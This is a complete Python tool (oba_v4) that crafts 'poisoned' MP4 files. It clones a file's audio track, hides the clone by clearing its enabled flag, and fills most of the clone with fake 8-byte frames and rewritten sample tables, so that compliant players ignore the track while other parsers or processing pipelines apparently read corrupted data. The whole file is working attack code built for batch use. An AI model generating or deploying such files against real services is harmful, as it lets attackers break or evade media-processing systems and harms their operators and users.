import copy
import os
import struct
import sys
import traceback

# CONFIGURATION (same as v3)
PERCENT = 10.0
POISON_SAMPLE_SIZE = 8

CONTAINERS = [b'moov', b'trak', b'edts', b'mdia', b'minf', b'stbl']

# oba_v4 (based on oba_v3) - identical poison recipe on the new second audio
# track, PLUS the hidden-track focus from the disabled-decoy approach: the
# new track's tkhd has its "track enabled" bit (0x000001) cleared, so a
# spec-compliant player never selects or decodes it at all (on top of it
# already being a non-default/never-referenced track). oba_v3 left the new
# track fully enabled; this is the only behavioral difference from v3 - every
# other line of the poison recipe (stsz/stsc/stts/mdhd, physical poison blob,
# stco reuse of trak #1's real mdat bytes, faststart layout) is unchanged.
#
# The source audio track (trak #1) is left 100% untouched - byte-identical,
# elst and all; nothing below ever writes to it. A full deep copy of its
# trak subtree becomes trak #2, and its copied stco is left pointing at the
# exact same physical bytes in mdat that trak #1 already uses (same offsets,
# just shifted identically to everything else when moov's size changes).
#
# Everything from here on mirrors oba_v3 exactly, just targeting trak #2's
# own (copied) stsz/stsc/stts/mdhd/stco instead of trak #1's: edts removed,
# stsz gets fake_frames poison entries, stsc gets one mega-chunk entry, stts
# gets one (fake_frames, 1) entry, mdhd.duration recomputed to match, tkhd
# enabled bit cleared. trak #1 never enters any of that code path.

class PoisonError(Exception):
    """Expected/recognized failure - unsupported or malformed source. Distinct
    from an unhandled bug so a batch runner can tell "doesn't fit the
    technique" apart from "the script itself broke"."""

def log(level, msg):
    prefixes = {"INFO": "[*]", "SUCCESS": "[+]", "ERROR": "[-]", "WARN": "[!]"}
    print(f"{prefixes.get(level, '[*]')} {msg}")

def parse_boxes(data):
    boxes = []
    i = 0
    while i < len(data):
        if i + 8 > len(data): break
        size, name = struct.unpack(">I4s", data[i:i+8])
        header_len = 8
        if size == 1:
            if i + 16 > len(data): break
            size = struct.unpack(">Q", data[i+8:i+16])[0]
            header_len = 16
        elif size == 0:
            size = len(data) - i
        if size < header_len or i + size > len(data): break
        box_data = data[i+header_len:i+size]
        if name in CONTAINERS:
            boxes.append({'name': name, 'children': parse_boxes(box_data), 'data': None})
        else:
            boxes.append({'name': name, 'children': [], 'data': box_data})
        i += size
    return boxes

def build_boxes(boxes):
    out = bytearray()
    for b in boxes:
        b_data = build_boxes(b['children']) if b['children'] else (b['data'] or b'')
        size = len(b_data) + 8
        out.extend(struct.pack(">I4s", size, b['name']))
        out.extend(b_data)
    return bytes(out)

def find_box(boxes, path):
    if not path: return [boxes]
    result = []
    for b in boxes:
        if b['name'] == path[0]:
            if len(path) == 1: result.append(b)
            else: result.extend(find_box(b['children'], path[1:]))
    return result

def require_box(boxes, path):
    """Like find_box(...)[0], but fails with a clear PoisonError instead of
    a raw IndexError when a mandatory box is missing/malformed."""
    found = find_box(boxes, path)
    if not found:
        raise PoisonError(f"Required box path {b'/'.join(path).decode('latin1')!r} not found - "
                          f"unsupported or malformed source.")
    return found[0]

def walk(boxes, fn):
    for b in boxes:
        fn(b)
        if b['children']:
            walk(b['children'], fn)

def snapshot_chunk_offset_boxes(moov_boxes):
    """Every stco/co64 in the tree, with its ORIGINAL (pristine, unshifted)
    offsets captured once. Shifting is always re-derived from this snapshot,
    never accumulated onto already-shifted data, so re-running a pass is safe.
    Runs AFTER trak #2 is spliced in, so its copied stco is captured here too
    and gets the same shift as everything else - keeping it pointed at the
    same real bytes as trak #1."""
    snapshots = []
    def _visit(b):
        if b['name'] in (b'stco', b'co64'):
            is_co64 = (b['name'] == b'co64')
            fmt_char = "Q" if is_co64 else "I"
            entry_sz = 8 if is_co64 else 4
            data = b['data']
            if len(data) < 8:
                raise PoisonError(f"Malformed {b['name'].decode('latin1')} box (too short).")
            cnt = struct.unpack(">I", data[4:8])[0]
            if 8 + cnt * entry_sz > len(data):
                raise PoisonError(f"Malformed {b['name'].decode('latin1')} box "
                                  f"(declares {cnt} entries but data is too short).")
            offsets = list(struct.unpack(f">{cnt}{fmt_char}", data[8:8+cnt*entry_sz]))
            snapshots.append({'box': b, 'orig_name': b['name'], 'orig_offsets': offsets})
    walk(moov_boxes, _visit)
    return snapshots

def apply_shift(snapshots, shift):
    for snap in snapshots:
        b = snap['box']
        offsets = [o + shift for o in snap['orig_offsets']]
        is_co64 = (snap['orig_name'] == b'co64') or (max(offsets, default=0) > 0xFFFFFFFF)
        fmt_char = "Q" if is_co64 else "I"
        b['name'] = b'co64' if is_co64 else b'stco'
        b['data'] = struct.pack(">II", 0, len(offsets)) + struct.pack(f">{len(offsets)}{fmt_char}", *offsets)

def get_track_id(tkhd_data):
    if len(tkhd_data) < 16:
        raise PoisonError("Malformed 'tkhd' box (too short to contain a track_ID).")
    is_v1 = tkhd_data[0] == 1
    if is_v1 and len(tkhd_data) < 24:
        raise PoisonError("Malformed version-1 'tkhd' box (too short to contain a track_ID).")
    return struct.unpack(">I", tkhd_data[20:24] if is_v1 else tkhd_data[12:16])[0]

def set_track_id(tkhd_data, new_id):
    off = 20 if tkhd_data[0] == 1 else 12
    return tkhd_data[:off] + struct.pack(">I", new_id) + tkhd_data[off+4:]

def clear_enabled_flag(tkhd_data):
    """Clear the 'track enabled' bit (0x000001) in tkhd's flags (the low 3
    bytes of the FullBox header, right after the version byte). A
    spec-compliant player must not select or decode a disabled track, so
    this is what actually hides the new track from playback - distinct from
    (and additional to) it simply not being anything else's default/alternate."""
    flags = int.from_bytes(tkhd_data[1:4], 'big')
    flags &= ~0x000001
    return tkhd_data[:1] + flags.to_bytes(3, 'big') + tkhd_data[4:]

def get_next_track_id(mvhd_data):
    if len(mvhd_data) < 100:
        raise PoisonError("Malformed 'mvhd' box (too short to contain next_track_ID).")
    is_v1 = mvhd_data[0] == 1
    if is_v1 and len(mvhd_data) < 112:
        raise PoisonError("Malformed version-1 'mvhd' box (too short to contain next_track_ID).")
    off = 108 if is_v1 else 96
    return struct.unpack(">I", mvhd_data[off:off+4])[0]

def set_next_track_id(mvhd_data, new_id):
    off = 108 if mvhd_data[0] == 1 else 96
    return mvhd_data[:off] + struct.pack(">I", new_id) + mvhd_data[off+4:]

def _build_poison_reproduction(input_file, output_file):
    """Does the actual work. Raises PoisonError for recognized/expected
    failures (bad input); lets any other exception propagate as a bug."""
    percent = PERCENT
    poison_sample_size = POISON_SAMPLE_SIZE
    log("INFO", "Initializing oba_v4 (Poison-Table reproduction, NEW second AUDIO "
               "track, DISABLED/hidden, source track untouched, always outputs faststart)...")
    log("INFO", f"Target: '{input_file}' | Real-content share on new track: {percent}%")

    if not os.path.exists(input_file):
        raise PoisonError(f"File '{input_file}' does not exist.")
    if os.path.getsize(input_file) < 16:
        raise PoisonError(f"File '{input_file}' is too small to be a valid MP4.")

    with open(input_file, "rb") as f:
        raw = f.read()

    top_boxes = []
    i = 0
    while i < len(raw):
        if i + 8 > len(raw): break
        size, name = struct.unpack(">I4s", raw[i:i+8])
        if size == 1:
            if i + 16 > len(raw):
                raise PoisonError("Truncated 64-bit box header at top level.")
            size = struct.unpack(">Q", raw[i+8:i+16])[0]
        elif size == 0:
            size = len(raw) - i
        if size < 8 or i + size > len(raw):
            raise PoisonError(f"Malformed top-level box '{name!r}' at offset {i} "
                              f"(declared size {size} doesn't fit in the file).")
        top_boxes.append({'name': name, 'offset': i, 'size': size})
        i += size

    moov_candidates = [b for b in top_boxes if b['name'] == b'moov']
    mdat_candidates = [b for b in top_boxes if b['name'] == b'mdat']
    if not moov_candidates or not mdat_candidates:
        raise PoisonError("Mandatory atoms ('moov' or 'mdat') missing - likely fragmented "
                          "(moof/mfra-based) MP4, which this script does not support.")
    if len(moov_candidates) > 1:
        log("WARN", f"{len(moov_candidates)} 'moov' boxes found; using the first, ignoring the rest.")
    if len(mdat_candidates) > 1:
        log("WARN", f"{len(mdat_candidates)} 'mdat' boxes found; using only the first as the real payload "
                    f"- any additional mdat data will be dropped from the output.")
    moov_entry, mdat_entry = moov_candidates[0], mdat_candidates[0]
    already_faststart = moov_entry['offset'] < mdat_entry['offset']
    log("INFO", f"Input layout: {'already faststart (moov before mdat)' if already_faststart else 'NOT faststart (mdat before moov) - will relocate moov'}")

    mdat_off, mdat_size = mdat_entry['offset'], mdat_entry['size']
    moov_off, moov_size = moov_entry['offset'], moov_entry['size']

    tail_edge = max(mdat_off + mdat_size, moov_off + moov_size)
    prefix_boxes = [b for b in top_boxes if b['name'] not in (b'moov', b'mdat') and b['offset'] < min(mdat_off, moov_off)]
    trailer_boxes = [b for b in top_boxes if b['name'] not in (b'moov', b'mdat') and b['offset'] >= tail_edge]
    prefix_bytes = b"".join(raw[b['offset']:b['offset']+b['size']] for b in prefix_boxes)
    trailer_bytes = b"".join(raw[b['offset']:b['offset']+b['size']] for b in trailer_boxes)

    if not prefix_bytes.startswith(b'\x00\x00\x00'):
        log("WARN", "Prefix bytes don't look like they start with a normal box header ('ftyp' expected first).")

    moov_boxes = parse_boxes(raw[moov_off+8:moov_off+moov_size])
    if not moov_boxes:
        raise PoisonError("'moov' box is empty or failed to parse.")

    source_audio_trak = None
    for trak in find_box(moov_boxes, [b'trak']):
        hdlr = find_box(trak['children'], [b'mdia', b'hdlr'])
        if hdlr and len(hdlr[0]['data']) >= 12 and hdlr[0]['data'][8:12] == b'soun':
            source_audio_trak = trak
            break
    if not source_audio_trak:
        raise PoisonError("No audio track ('soun' handler) found in moov.")

    # --- Duplicate the source audio trak wholesale. source_audio_trak itself
    # is never touched again below - only the copy is.
    new_trak = copy.deepcopy(source_audio_trak)
    edts = find_box(new_trak['children'], [b'edts'])
    if edts:
        new_trak['children'] = [c for c in new_trak['children'] if c is not edts[0]]
        log("INFO", "New track: removed copied edts/elst box.")
    else:
        log("INFO", "New track: source had no edts/elst to begin with - nothing to remove.")

    tkhd_all = find_box(moov_boxes, [b'trak', b'tkhd'])
    mvhd = require_box(moov_boxes, [b'mvhd'])
    existing_ids = [get_track_id(t['data']) for t in tkhd_all]
    new_id = max(existing_ids + [get_next_track_id(mvhd['data']) - 1]) + 1
    new_tkhd = require_box(new_trak['children'], [b'tkhd'])
    new_tkhd['data'] = set_track_id(new_tkhd['data'], new_id)
    new_tkhd['data'] = clear_enabled_flag(new_tkhd['data'])
    mvhd['data'] = set_next_track_id(mvhd['data'], new_id + 1)
    log("INFO", f"New track assigned track_ID={new_id}, mvhd.next_track_ID={new_id + 1}, "
               f"tkhd enabled bit cleared (track hidden from playback).")

    # Splice the new trak in right after the source audio trak. Identity
    # lookup (not list.index, which compares by ==) - moov_boxes can
    # legitimately hold two structurally-equal trak dicts (e.g. re-running
    # this on already-poisoned output), and value equality would silently
    # insert at the wrong position in that case.
    insert_at = next(idx for idx, t in enumerate(moov_boxes) if t is source_audio_trak) + 1
    moov_boxes.insert(insert_at, new_trak)

    stbl = require_box(new_trak['children'], [b'mdia', b'minf', b'stbl'])
    stsz = require_box(stbl['children'], [b'stsz'])
    stsc = require_box(stbl['children'], [b'stsc'])
    stts = require_box(stbl['children'], [b'stts'])
    mdhd = require_box(new_trak['children'], [b'mdia', b'mdhd'])
    stco_res = find_box(stbl['children'], [b'stco'])
    co64_res = find_box(stbl['children'], [b'co64'])
    if not stco_res and not co64_res:
        raise PoisonError("Audio track has neither 'stco' nor 'co64' - malformed or unsupported "
                          "(e.g. fragmented MP4, where sample offsets live in moof/trun instead).")
    new_stco_box = stco_res[0] if stco_res else co64_res[0]

    if len(stsz['data']) < 12:
        raise PoisonError("Malformed 'stsz' box (too short).")
    sample_size, real_frames = struct.unpack(">II", stsz['data'][4:12])
    if sample_size != 0:
        raise PoisonError("Constant-size stsz not supported by this reproduction "
                          "(source likely uncompressed/raw samples, unusual for AAC/MP3).")
    if real_frames == 0:
        raise PoisonError("Audio track has zero samples.")
    if len(stsz['data']) < 12 + real_frames * 4:
        raise PoisonError("Malformed 'stsz' box (declares more samples than it has data for).")

    ratio = 100.0 / percent
    total_frames = int(real_frames * ratio)
    fake_frames = total_frames - real_frames
    if fake_frames <= 0:
        raise PoisonError(f"Source track too short for PERCENT={percent} "
                          f"(real_frames={real_frames} already implies 0 fake frames).")
    log("INFO", f"Real frames: {real_frames}  Fake frames: {fake_frames}  Total: {total_frames}")

    if len(new_stco_box['data']) < 8:
        raise PoisonError("Malformed audio 'stco'/'co64' box (too short).")
    real_chunk_count = struct.unpack(">I", new_stco_box['data'][4:8])[0]

    if len(mdhd['data']) < 4:
        raise PoisonError("Malformed 'mdhd' box (too short).")

    # --- stsz: append fake_frames entries of poison_sample_size ---
    data = stsz['data']
    sizes = list(struct.unpack(f">{real_frames}I", data[12:12+real_frames*4]))
    sizes.extend([poison_sample_size] * fake_frames)
    stsz['data'] = data[:4] + struct.pack(">II", 0, len(sizes)) + struct.pack(f">{len(sizes)}I", *sizes)

    # --- stsc: one new entry, samples_per_chunk = fake_frames - the whole
    # fake tail is ONE chunk, not fake_frames separate ones.
    data = stsc['data']
    if len(data) < 8:
        raise PoisonError("Malformed 'stsc' box (too short).")
    cnt = struct.unpack(">I", data[4:8])[0]
    if 8 + cnt * 12 > len(data):
        raise PoisonError("Malformed 'stsc' box (declares more entries than it has data for).")
    entries = [struct.unpack(">III", data[8+i*12:20+i*12]) for i in range(cnt)]
    last_desc = entries[-1][2] if entries else 1
    entries.append((real_chunk_count + 1, fake_frames, last_desc))
    new_stsc = bytearray(data[:4] + struct.pack(">I", len(entries)))
    for e in entries:
        new_stsc.extend(struct.pack(">III", *e))
    stsc['data'] = bytes(new_stsc)

    # --- stts: append ONE new entry (fake_frames, 1) covering the poison tail.
    data = stts['data']
    cnt = struct.unpack(">I", data[4:8])[0]
    if 8 + cnt * 8 > len(data):
        raise PoisonError("Malformed 'stts' box (declares more entries than it has data for).")
    stts_entries = [struct.unpack(">II", data[8+i*8:16+i*8]) for i in range(cnt)]
    stts_entries.append((fake_frames, 1))
    new_stts = bytearray(data[:4] + struct.pack(">I", len(stts_entries)))
    for sc, sd in stts_entries:
        new_stts.extend(struct.pack(">II", sc, sd))
    stts['data'] = bytes(new_stts)
    log("INFO", f"Extended new track's stts with ({fake_frames}, 1) - "
               f"{len(stts_entries)} entries total.")

    # --- mdhd: recompute duration = sum(sample_count * sample_delta) over
    # the now-extended stts, so mdhd is internally consistent with its own
    # (copied+poisoned) stts.
    total_units = sum(sc * sd for sc, sd in stts_entries)
    mver = mdhd['data'][0]
    if mver == 1:
        if len(mdhd['data']) < 32:
            raise PoisonError("Malformed version-1 'mdhd' box (too short).")
        mdhd['data'] = mdhd['data'][:24] + struct.pack(">Q", total_units) + mdhd['data'][32:]
    else:
        if len(mdhd['data']) < 20:
            raise PoisonError("Malformed version-0 'mdhd' box (too short).")
        mdhd['data'] = mdhd['data'][:16] + struct.pack(">I", total_units) + mdhd['data'][20:]
    log("INFO", f"Recomputed new track's mdhd.duration = {total_units} media-timescale units.")

    # Physical poison blob - the only genuinely new payload bytes; the new
    # track's real portion reuses trak #1's existing mdat bytes via its
    # copied (then shifted) stco entries, at zero extra file size.
    poison_unit = struct.pack(">I", 4) + b'\x00' * 4
    assert len(poison_unit) == poison_sample_size
    poison_blob = poison_unit * fake_frames

    snapshots = snapshot_chunk_offset_boxes(moov_boxes)

    def apply_all(shift, poison_chunk_offset):
        apply_shift(snapshots, shift)
        b = new_stco_box
        is_co64 = (b['name'] == b'co64')
        fmt_char = "Q" if is_co64 else "I"
        entry_sz = 8 if is_co64 else 4
        cnt = struct.unpack(">I", b['data'][4:8])[0]
        offsets = list(struct.unpack(f">{cnt}{fmt_char}", b['data'][8:8+cnt*entry_sz]))
        offsets.append(poison_chunk_offset)
        if max(offsets) > 0xFFFFFFFF and not is_co64:
            b['name'] = b'co64'
            fmt_char = "Q"
        b['data'] = struct.pack(">II", 0, len(offsets)) + struct.pack(f">{len(offsets)}{fmt_char}", *offsets)

    # Pass 1: placeholders, just to measure the final moov size.
    apply_all(0, 0)
    new_moov_body = build_boxes(moov_boxes)
    new_moov_size = len(new_moov_body) + 8

    new_mdat_offset = len(prefix_bytes) + new_moov_size
    shift = new_mdat_offset - mdat_off
    poison_chunk_offset = new_mdat_offset + mdat_size

    # Pass 2: real values.
    apply_all(shift, poison_chunk_offset)
    new_moov_body = build_boxes(moov_boxes)
    new_moov_size = len(new_moov_body) + 8
    if len(prefix_bytes) + new_moov_size != new_mdat_offset:
        raise PoisonError("Internal consistency check failed: moov size changed between passes "
                          "(likely crossed the 32-bit offset boundary on a huge source).")

    try:
        with open(output_file, "wb") as out:
            out.write(prefix_bytes)
            out.write(struct.pack(">I4s", new_moov_size, b'moov'))
            out.write(new_moov_body)
            out.write(raw[mdat_off:mdat_off+mdat_size])   # mdat payload, byte-identical, just relocated
            out.write(poison_blob)                          # fake_frames*poison_sample_size bytes, appended raw
            out.write(trailer_bytes)                        # whatever genuinely trailed the original file
    except OSError as e:
        raise PoisonError(f"Failed to write output file '{output_file}': {e}")

    log("SUCCESS", f"Wrote '{output_file}': source track untouched, new track_ID={new_id} "
                   f"(DISABLED/hidden) with {real_frames} real / {fake_frames} poisoned frames "
                   f"(real portion reuses source mdat bytes, +{len(poison_blob)} bytes added), "
                   f"layout={'faststart (unchanged)' if already_faststart else 'converted to faststart'}, "
                   f"shift={shift}")

def build_poison_reproduction(input_file, output_file):
    """Public entry point. Never raises - returns True on success, False on
    any failure (expected or not), after logging a clean message. Safe to
    call in a loop over many files without a wrapping try/except."""
    try:
        _build_poison_reproduction(input_file, output_file)
        return True
    except PoisonError as e:
        log("ERROR", f"{input_file}: {e}")
        return False
    except Exception as e:
        log("ERROR", f"{input_file}: unexpected {type(e).__name__}: {e}")
        log("ERROR", traceback.format_exc().strip().replace("\n", "\n    "))
        return False

if __name__ == "__main__":
    if len(sys.argv) != 3:
        print("Usage: python oba_v4.py <pristine_input.mp4> <output.mp4>", file=sys.stderr)
        sys.exit(1)
    ok = build_poison_reproduction(sys.argv[1], sys.argv[2])
    sys.exit(0 if ok else 1)
